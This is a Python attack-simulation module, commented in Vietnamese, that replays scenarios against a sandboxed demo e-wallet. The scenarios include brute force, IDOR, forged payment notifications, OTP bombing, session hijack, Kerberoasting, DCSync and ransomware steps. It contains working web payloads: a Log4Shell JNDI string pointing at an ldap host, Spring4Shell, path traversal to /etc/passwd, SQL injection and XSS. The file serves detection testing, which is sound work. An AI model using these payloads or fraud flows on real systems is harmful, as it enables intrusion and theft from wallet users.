"""Bộ mô phỏng tấn công (US-2.1, 2.2).

AN TOÀN: không có ô nhập mục tiêu. Mọi request đi qua ASGITransport TRONG TIẾN TRÌNH tới ví mẫu của chính
workspace đó; không mở kết nối mạng nào. Địa chỉ IP kẻ tấn công lấy từ dải tài liệu (RFC 5737), chỉ là chuỗi trong log.
"""
from __future__ import annotations

import asyncio
import secrets
import time
import uuid

import httpx

from ..db import session_scope
from .middleware import SIM_HOST
from .momo import ipn_signature
from .seed import DEMO_VICTIM, WALLET_PASSWORD

INTERNAL_BASE = "http://momo-mini.internal"  # cố định, không đổi được từ bên ngoài
ATTACKER_ACCOUNT = "9704229912345678"
MULE_ACCOUNT = "0388123456"
HIJACK_ACCOUNT = "9704229987654321"  # tài khoản nhận của kẻ đánh cắp phiên: là một kẻ khác, không dùng chung tài khoản với vụ chiếm tài khoản
EMULATOR = "Android SDK built for x86 / emulator-5554"

SCENARIOS = {
    "brute_force": {"name": "Dò mật khẩu hàng loạt", "desc": "Một IP thử nhiều mật khẩu phổ biến vào 15 tài khoản."},
    "ipn_forgery": {"name": "Giả mạo IPN", "desc": "Không có khóa bí mật của shop, kẻ gian vẫn gửi IPN báo đã thanh toán, có lần còn sửa số tiền."},
    "idor": {"name": "Dò mã giao dịch qua API", "desc": "Một tài khoản hợp lệ lần lượt xem 30 mã giao dịch thanh toán của người khác."},
    "exploit_scan": {"name": "Dò khai thác lỗ hổng web", "desc": "Một IP gửi payload Log4Shell, Spring4Shell, path traversal, SQL injection vào API của ví."},
    "money_mule": {"name": "Tài khoản nhận tiền lừa đảo", "desc": "Kẻ gian giả danh nhân viên giao hàng, dụ 4 người khác nhau cùng chuyển tiền vào một tài khoản."},
    "session_hijack": {"name": "Đánh cắp phiên đăng nhập", "desc": "Token đăng nhập của user0077 bị mã độc lấy mất; kẻ gian dùng lại từ máy khác để thêm người nhận và chuyển tiền."},
    "otp_bombing": {"name": "Dò và dội mã OTP", "desc": "Kẻ gian có mật khẩu của user0150, liên tục yêu cầu gửi OTP rồi thử đoán mã."},
    "api_scraping": {"name": "Cào dữ liệu qua API", "desc": "Một IP gọi API 150 lần trong chưa đầy một phút."},
    "admin_probe": {"name": "Dò quyền trang quản trị", "desc": "Một tài khoản thường liên tục gọi vào trang quản trị nội bộ."},
    "rooted_takeover": {"name": "Chiếm tài khoản từ máy đã root", "desc": "Đăng nhập user0260 từ điện thoại thật đã root có gắn Frida, rồi chuyển gần hết số dư."},
    "account_takeover": {"name": "Chiếm tài khoản từ máy giả lập", "desc": f"Đăng nhập {DEMO_VICTIM} từ máy giả lập, thêm người thụ hưởng, lừa lấy OTP rồi chuyển gần hết số dư."},
}


def internal_client() -> httpx.AsyncClient:
    from ..main import app

    transport = httpx.ASGITransport(app=app, client=(SIM_HOST, 0))
    return httpx.AsyncClient(transport=transport, base_url=INTERNAL_BASE, timeout=30)


def _h(ip: str, attack_id: str | None, device: str = "") -> dict:
    h = {"x-forwarded-for": ip, "x-device": device or "python-requests/2.31", "user-agent": device or "python-requests/2.31"}
    if attack_id:
        h["x-sim-attack"] = attack_id
    return h


async def _brute(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    ip = "203.0.113.45"
    pwds = ["123456", "password", "momo@2024"]
    n = 0
    for i in range(15):
        user = f"user{(i * 31) % 500 + 1:04d}"
        for p in pwds:
            await c.post(f"/momo/{ws}/api/login", json={"username": user, "password": p, "device": "python-requests/2.31"}, headers=_h(ip, aid))
            n += 1
            await asyncio.sleep(0.05)
    return n


async def _ipn(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    """Kẻ gian giả IPN báo "đã thanh toán" cho đơn đang chờ của một shop, không có khóa bí mật nên chữ ký sai.
    Chỉ dùng thông tin nhìn được từ ngoài: mã merchant công khai, mã đơn đoán theo dãy."""
    ip, mcode = "198.51.100.23", "MOMOSHOP03"
    n = 0
    for k in range(4):
        code = f"ORD{100240 + k * 3}"
        for tamper in (False, True):
            d = {"partnerCode": mcode, "orderId": code, "requestId": uuid.uuid4().hex, "amount": 1000 if tamper else 120000,
                 "orderInfo": "Thanh toan don hang", "orderType": "momo_wallet", "transId": str(int(time.time() * 1000)),
                 "resultCode": 0, "message": "Successful.", "payType": "qr", "responseTime": int(time.time() * 1000), "extraData": ""}
            d["signature"] = ipn_signature(d, "AK" + secrets.token_hex(6), secrets.token_hex(16))  # không có khóa thật
            await c.post(f"/momo/{ws}/merchant/ipn", json=d, headers=_h(ip, aid))
            n += 1
            await asyncio.sleep(0.1)
    return n


async def _idor(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    ip, dev, user = "203.0.113.77", "Postman/10.24", "user0108"
    r = await c.post(f"/momo/{ws}/api/login", json={"username": user, "password": WALLET_PASSWORD, "device": dev}, headers=_h(ip, aid, dev))
    n = 1
    tok = r.json().get("token") if r.status_code == 200 else ""
    for i in range(30):
        h = _h(ip, aid, dev)
        h["authorization"] = f"Bearer {tok}"
        await c.get(f"/momo/{ws}/api/payments/ORD{100000 + i}", headers=h)
        n += 1
        await asyncio.sleep(0.05)
    return n


async def _ato(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    ip = "192.0.2.66"
    r = await c.post(f"/momo/{ws}/api/login", json={"username": DEMO_VICTIM, "password": WALLET_PASSWORD, "device": EMULATOR},
                     headers=_h(ip, aid, EMULATOR))
    n = 1
    if r.status_code != 200:
        return n
    h = _h(ip, aid, EMULATOR)
    h["authorization"] = f"Bearer {r.json()['token']}"
    me = await c.get(f"/momo/{ws}/api/me", headers=h)
    bal = me.json().get("balance", 0) if me.status_code == 200 else 0
    await asyncio.sleep(0.3)
    await c.post(f"/momo/{ws}/api/beneficiaries", json={"account_no": ATTACKER_ACCOUNT, "name": "TRAN VAN X"}, headers=h)
    await asyncio.sleep(0.3)
    amt = int(bal * 0.95)
    r = await c.post(f"/momo/{ws}/api/transfer", json={"to_account": ATTACKER_ACCOUNT, "amount": amt}, headers=h)
    n += 3
    if r.status_code == 428:  # ví yêu cầu OTP: kẻ gian gọi điện giả danh, lừa nạn nhân đọc mã OTP
        otp = r.json()["detail"]["demo_otp"]
        await asyncio.sleep(0.5)
        await c.post(f"/momo/{ws}/api/transfer", json={"to_account": ATTACKER_ACCOUNT, "amount": amt, "otp": otp}, headers=h)
        n += 1
    return n


async def _exploit(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    ip = "203.0.113.99"
    jndi = "${jndi:ldap://203.0.113.99:1389/a}"
    reqs = [
        ("GET", f"/momo/{ws}/api/me", {"user-agent": jndi}),
        ("GET", f"/momo/{ws}/api/me?q=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.99%3A1389%2Fa%7D", {}),
        ("POST", f"/momo/{ws}/api/login?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x", {}),
        ("GET", f"/momo/{ws}/api/payments/..%2f..%2f..%2fetc%2fpasswd", {}),
        ("GET", f"/momo/{ws}/api/payments/ORD100001?id=1%27%20OR%20%271%27%3D%271", {}),
        ("GET", f"/momo/{ws}/api/payments/ORD100002?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", {}),
    ]
    n = 0
    # payload nằm trong body JSON (không có trong URL hay header)
    await c.post(f"/momo/{ws}/api/transfer", json={"to_account": "0912 UNION SELECT password FROM users--", "amount": 1000},
                 headers=_h(ip, aid, "Mozilla/5.0 (compatible; scanner)"))
    n += 1
    for _ in range(2):
        for m, url, extra_h in reqs:
            h = _h(ip, aid, "Mozilla/5.0 (compatible; scanner)")
            h.update(extra_h)
            if m == "GET":
                await c.get(url, headers=h)
            else:
                await c.post(url, json={"username": "admin", "password": "x"}, headers=h)
            n += 1
            await asyncio.sleep(0.1)
    return n


def _wallet_profile(ws: str, username: str) -> tuple[str, str]:
    from .seed import victim_profile

    return victim_profile(username)


async def _victim_login(c, ws, aid, username):
    dev, ip = _wallet_profile(ws, username)
    r = await c.post(f"/momo/{ws}/api/login", json={"username": username, "password": WALLET_PASSWORD, "device": dev}, headers=_h(ip, aid, dev))
    if r.status_code != 200:
        return None, dev, ip
    h = _h(ip, aid, dev)
    h["authorization"] = f"Bearer {r.json()['token']}"
    return h, dev, ip


async def _mule(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    """Kẻ gian giả danh giao hàng / hoàn tiền, dụ nhiều người khác nhau chuyển vào cùng một tài khoản."""
    n, done = 0, 0
    for k in range(16):
        if done >= 4:
            break
        user = f"user{101 + k * 23:04d}"
        h, _, _ = await _victim_login(c, ws, aid, user)
        n += 1
        if not h:
            continue
        me = await c.get(f"/momo/{ws}/api/me", headers=h)
        bal = me.json().get("balance", 0) if me.status_code == 200 else 0
        amt = min(1_250_000 + 150_000 * done, int(bal * 0.6) // 10_000 * 10_000)
        if amt < 200_000:
            continue
        await c.post(f"/momo/{ws}/api/beneficiaries", json={"account_no": MULE_ACCOUNT, "name": "NGUYEN VAN GIAO HANG"}, headers=h)
        await asyncio.sleep(0.2)
        r = await c.post(f"/momo/{ws}/api/transfer", json={"to_account": MULE_ACCOUNT, "amount": amt}, headers=h)
        n += 3
        done += 1 if r.status_code == 200 else 0
        await asyncio.sleep(0.3)
    return n


async def _hijack(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    h, dev, ip = await _victim_login(c, ws, aid, "user0077")
    if not h:
        return 1
    me = await c.get(f"/momo/{ws}/api/me", headers=h)
    bal = me.json().get("balance", 0) if me.status_code == 200 else 0
    await asyncio.sleep(0.4)
    # kẻ gian dùng lại đúng token đó từ máy khác
    bad = _h("198.51.100.77", aid, "okhttp/4.9.3 (Linux; Android 11; SM-A515F)")
    bad["authorization"] = h["authorization"]
    await c.get(f"/momo/{ws}/api/me", headers=bad)
    await asyncio.sleep(0.3)
    await c.post(f"/momo/{ws}/api/beneficiaries", json={"account_no": HIJACK_ACCOUNT, "name": "LE VAN Y"}, headers=bad)
    await asyncio.sleep(0.3)
    await c.post(f"/momo/{ws}/api/transfer", json={"to_account": HIJACK_ACCOUNT, "amount": max(50_000, min(1_800_000, int(bal * 0.8) // 10_000 * 10_000))},
                 headers=bad)
    return 5


async def _otp(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    ip, dev, user = "198.51.100.140", "Mozilla/5.0 (Linux; Android 12; SM-A125F)", "user0150"
    r = await c.post(f"/momo/{ws}/api/login", json={"username": user, "password": WALLET_PASSWORD, "device": dev}, headers=_h(ip, aid, dev))
    if r.status_code != 200:
        return 1
    h = _h(ip, aid, dev)
    h["authorization"] = f"Bearer {r.json()['token']}"
    n = 1
    for _ in range(6):  # dội OTP: thiết bị mới nên mỗi lần chuyển tiền ví lại gửi một mã
        await c.post(f"/momo/{ws}/api/transfer", json={"to_account": ATTACKER_ACCOUNT, "amount": 300_000}, headers=h)
        n += 1
        await asyncio.sleep(0.15)
    for k in range(6):  # dò mã
        await c.post(f"/momo/{ws}/api/transfer", json={"to_account": ATTACKER_ACCOUNT, "amount": 300_000, "otp": f"{(k * 173911) % 1000000:06d}"}, headers=h)
        n += 1
        await asyncio.sleep(0.15)
    return n


async def _scrape(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    ip = "203.0.113.180"
    for i in range(150):
        await c.get(f"/momo/{ws}/api/me?page={i}", headers=_h(ip, aid, "python-httpx/0.27"))
    return 150


async def _admin(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    h, _, _ = await _victim_login(c, ws, aid, "user0333")  # tài khoản thường, đăng nhập hợp lệ từ máy quen
    if not h:
        return 1
    for _ in range(6):
        await c.get(f"/momo/{ws}/admin/overview", headers=h)
        await asyncio.sleep(0.2)
    return 7


async def _rooted(c: httpx.AsyncClient, ws: str, aid: str) -> int:
    ip, dev, user = "192.0.2.90", "Xiaomi Redmi Note 12 / Android 13 (rooted; Magisk; frida-server)", "user0260"
    hd = _h(ip, aid, dev)
    hd["x-app-integrity"] = "fail"
    r = await c.post(f"/momo/{ws}/api/login", json={"username": user, "password": WALLET_PASSWORD, "device": dev}, headers=hd)
    if r.status_code != 200:
        return 1
    hd["authorization"] = f"Bearer {r.json()['token']}"
    me = await c.get(f"/momo/{ws}/api/me", headers=hd)
    bal = me.json().get("balance", 0) if me.status_code == 200 else 0
    amt = max(50_000, int(bal * 0.9) // 10_000 * 10_000)
    await c.post(f"/momo/{ws}/api/beneficiaries", json={"account_no": ATTACKER_ACCOUNT, "name": "PHAM VAN Z"}, headers=hd)
    r = await c.post(f"/momo/{ws}/api/transfer", json={"to_account": ATTACKER_ACCOUNT, "amount": amt}, headers=hd)
    if r.status_code == 428:
        await c.post(f"/momo/{ws}/api/transfer", json={"to_account": ATTACKER_ACCOUNT, "amount": amt, "otp": r.json()["detail"]["demo_otp"]}, headers=hd)
    return 5


# ------------------------------------------------------------------ hạ tầng mẫu (AD mẫu, EDR mẫu) qua cổng /lab của ví mẫu
# Kẻ tấn công thao tác "bên trong" mạng mẫu: mỗi request chỉ khiến DC mẫu / EDR mẫu ghi event (xem target/lab.py).
async def _lab(c: httpx.AsyncClient, ws: str, aid: str | None, path: str, body: dict, ip: str) -> httpx.Response:
    return await c.post(f"/momo/{ws}/lab/{path}", json=body, headers=_h(ip, aid, "lab-operator"))


async def _kerberoast(c: httpx.AsyncClient, ws: str, aid: str | None, account: str = "binh.tran", host: str = "WS-03") -> int:
    """Một tài khoản nhân viên đã bị chiếm xin vé RC4 cho mọi tài khoản dịch vụ có SPN để bẻ mật khẩu ngoại tuyến."""
    from .ad import SERVICES, host_ip

    await _lab(c, ws, aid, "kerberos/tgs", {"account": account, "host": host, "services": list(SERVICES), "encryption": "rc4",
                                            "spacing_ms": 400}, host_ip(host))
    return 1


async def _dcsync(c: httpx.AsyncClient, ws: str, aid: str | None, account: str = "svc_backup", host: str = "WS-05") -> int:
    """Tài khoản dịch vụ sao lưu (bị cấp nhầm quyền sao chép thư mục) gửi yêu cầu sao chép từ một máy trạm: DCSync."""
    from .ad import host_ip

    await _lab(c, ws, aid, "drsuapi/getncchanges", {"account": account, "host": host, "dc": "DC01"}, host_ip(host))
    return 1


async def _ticket(c: httpx.AsyncClient, ws: str, aid: str | None, account: str = "adm.quantri", host: str = "WS-09",
                  target: str = "SRV-APP01") -> int:
    """Vé TGT tự tạo (thời hạn 10 năm, RC4) cho tài khoản quản trị miền, dùng để vào máy chủ."""
    from .ad import host_ip

    await _lab(c, ws, aid, "kerberos/forged-tgt", {"account": account, "host": host, "target_host": target}, host_ip(host))
    return 1


async def _ransom(c: httpx.AsyncClient, ws: str, aid: str | None, host: str = "SRV-FILE02", account: str = "adm.tuan", files: int = 250) -> int:
    """Trên máy chủ tệp: xóa bản sao bóng, tắt khôi phục, rồi mã hóa (đổi tên) hàng loạt tệp và thả thư đòi tiền."""
    from .ad import host_ip

    ip = host_ip(host)
    n = 0
    for cmd in ("whoami", "shadow_delete_all", "bcdedit_no_recovery"):
        await _lab(c, ws, aid, "endpoint/exec", {"host": host, "account": account, "command": cmd}, ip)
        n += 1
        await asyncio.sleep(0.2)
    await _lab(c, ws, aid, "endpoint/encrypt", {"host": host, "account": account, "count": files}, ip)
    return n + 1


CAMPAIGN_IP = "203.0.113.66"


async def _campaign(c: httpx.AsyncClient, ws: str, aid: str | None) -> int:
    """Chiến dịch nhiều bước, một câu chuyện qua các lớp:
    1) dò khai thác API ví từ 203.0.113.66; 2) đăng nhập từ xa vào WS-07 bằng tài khoản an.nguyen đã lộ, từ cùng IP;
    3) Kerberoasting từ WS-07; 4) dùng svc_backup (mật khẩu bẻ được, bị cấp nhầm quyền sao chép) để DCSync;
    5) vé TGT tự tạo cho adm.quantri vào SRV-FILE01; 6) xóa bản sao bóng và mã hóa tệp phòng Kinh doanh trên SRV-FILE01."""
    from .ad import host_ip

    ip, ws_host, n = CAMPAIGN_IP, "WS-07", 0
    jndi = "${jndi:ldap://203.0.113.66:1389/x}"
    for url, extra_h in ((f"/momo/{ws}/api/me", {"user-agent": jndi}), (f"/momo/{ws}/api/payments/..%2f..%2fetc%2fpasswd", {}),
                         (f"/momo/{ws}/api/me?q=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.66%3A1389%2Fx%7D", {})):
        h = _h(ip, aid, "Mozilla/5.0 (compatible; scanner)")
        h.update(extra_h)
        await c.get(url, headers=h)
        n += 1
        await asyncio.sleep(0.2)
    await asyncio.sleep(1.5)
    await _lab(c, ws, aid, "remote-logon", {"account": "an.nguyen", "host": ws_host}, ip)
    for cmd in ("whoami", "net_group_admins"):
        await _lab(c, ws, aid, "endpoint/exec", {"host": ws_host, "account": "an.nguyen", "command": cmd}, host_ip(ws_host))
    n += 3
    await asyncio.sleep(2.5)
    n += await _kerberoast(c, ws, aid, "an.nguyen", ws_host)
    await asyncio.sleep(2.5)
    n += await _dcsync(c, ws, aid, "svc_backup", ws_host)
    await asyncio.sleep(2.5)
    n += await _ticket(c, ws, aid, "adm.quantri", ws_host, "SRV-FILE01")
    await asyncio.sleep(2.5)
    n += await _ransom(c, ws, aid, "SRV-FILE01", "adm.quantri", 300)
    return n


async def _concurrent(c: httpx.AsyncClient, ws: str, aid: str | None) -> int:
    """Tấn công đồng loạt: bốn kịch bản khác nhau chạy cùng lúc từ các IP / máy khác nhau."""
    res = await asyncio.gather(_brute(c, ws, aid), _ipn(c, ws, aid), _exploit(c, ws, aid),
                               _kerberoast(c, ws, aid, "lan.bui", "WS-08"))
    return sum(res)


SCENARIOS.update({
    "kerberoasting": {"name": "Kerberoasting tài khoản dịch vụ", "desc": "Tài khoản binh.tran trên WS-03 xin vé RC4 cho 6 tài khoản dịch vụ có SPN để bẻ mật khẩu ngoại tuyến.", "group": "infra"},
    "dcsync": {"name": "DCSync từ máy trạm", "desc": "Tài khoản svc_backup (bị cấp nhầm quyền sao chép thư mục) gửi yêu cầu sao chép tới DC01 từ máy trạm WS-05.", "group": "infra"},
    "ticket_abuse": {"name": "Vé Kerberos tự tạo (Golden Ticket)", "desc": "Vé TGT tự tạo thời hạn 10 năm, mã hóa RC4, cho adm.quantri, dùng từ WS-09 để vào SRV-APP01.", "group": "infra"},
    "ransomware": {"name": "Mã hóa dữ liệu đòi tiền", "desc": "Trên SRV-FILE02: xóa bản sao bóng, tắt khôi phục, đổi tên 250 tệp sang .vmlock và thả thư đòi tiền.", "group": "infra"},
    "campaign": {"name": "Chiến dịch nhiều bước: từ API ví tới mã hóa máy chủ", "group": "combo",
                 "desc": "203.0.113.66 dò khai thác API ví, đăng nhập từ xa bằng tài khoản lộ, Kerberoasting, DCSync, vé tự tạo, rồi mã hóa SRV-FILE01 (Business)."},
    "concurrent": {"name": "Tấn công đồng loạt", "group": "combo",
                   "desc": "Cùng lúc: dò mật khẩu (203.0.113.45), giả mạo IPN (198.51.100.23), dò khai thác (203.0.113.99), Kerberoasting từ WS-08."},
})

_FN = {"kerberoasting": _kerberoast, "dcsync": _dcsync, "ticket_abuse": _ticket, "ransomware": _ransom, "campaign": _campaign,
       "concurrent": _concurrent,
       "otp_bombing": _otp,"api_scraping": _scrape, "admin_probe": _admin, "rooted_takeover": _rooted, "money_mule": _mule, "session_hijack": _hijack, "exploit_scan": _exploit, "brute_force": _brute, "ipn_forgery": _ipn, "idor": _idor, "account_takeover": _ato}


async def run_scenario_async(ws: str, scenario: str) -> dict:
    if scenario not in _FN:
        raise ValueError("Kịch bản không hợp lệ")
    aid = f"sim-{scenario}-{uuid.uuid4().hex[:6]}"
    t0 = time.time()
    async with internal_client() as c:
        n = await _FN[scenario](c, ws, aid)
    return {"attack_id": aid, "requests": n, "seconds": round(time.time() - t0, 2)}


def run_scenario(ws: str, scenario: str, *, analyze: bool = True) -> dict:
    res = asyncio.run(run_scenario_async(ws, scenario))
    if analyze:
        from ..agents import pipeline

        with session_scope() as db:
            res["pipeline"] = pipeline.run(db, ws)
    return res
